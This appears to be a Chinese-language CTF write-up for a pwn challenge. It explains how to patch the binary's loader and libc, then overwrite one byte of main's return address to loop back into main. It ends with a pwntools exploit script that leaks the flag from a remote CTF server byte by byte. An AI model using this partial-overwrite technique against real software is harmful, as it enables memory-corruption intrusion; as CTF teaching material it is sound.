

![Pasted image 20261009104131.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261009104131.png>)

> [!IMPORTANT]
> 首先最关键的是要先把题目给的本地elf在本地修改为题目给的ld解释器和libc

`patchelf --set-interpreter ./ld-linux-x86-64.so.2 ./d`
`patchelf --set-rpath . ./d`

然后继续调试，观察我们的main的返回地址：

![Pasted image 20261009104408.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261009104408.png>)

由于我们只能覆盖一个字节，先看看这个范围内的汇编代码

![Pasted image 20261009104441.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261009104441.png>)

![Pasted image 20261009104458.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261009104458.png>)

注意观察所有call的汇编指令

![Pasted image 20261009104527.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261009104527.png>)

这里有个似乎比较有用的指令，

这里的话是调用rsp+0x8，由于我们用本地glibc跑的时候，大概知道是__libc_start_main_ptr的位置，而通过IDA Xrefs 可以追溯到一开始的汇编操作：

![Pasted image 20261009104728.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261009104728.png>)

以及最上边的汇编：

![Pasted image 20261009104804.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261009104804.png>)

结合这两处可知，程序将main的地址存储到了rsp+0x8，接着调用call rax就可以调用main函数




---
# exp

```python
from pwn import *

context.log_level='error'
context.arch='amd64'
context.os='linux'

# p=process('./d')
e=ELF('./d')
p=remote('nc1.ctfplus.cn', 13987)

flag=b''

for i in range(50):
    payload=cyclic(0x40)+p64(0)+b'\x89'
    p.recvuntil('but just one byte:\n')
    # gdb.attach(p)
    flag+=p.recv(1)
    if(flag.endswith(b'\n')):
        break
    p.send(payload)
print(flag.decode())

p.interactive()
```

![Pasted image 20261009104305.png](<../content/binary/pwn新学习方案知识库/图片/Pasted image 20261009104305.png>)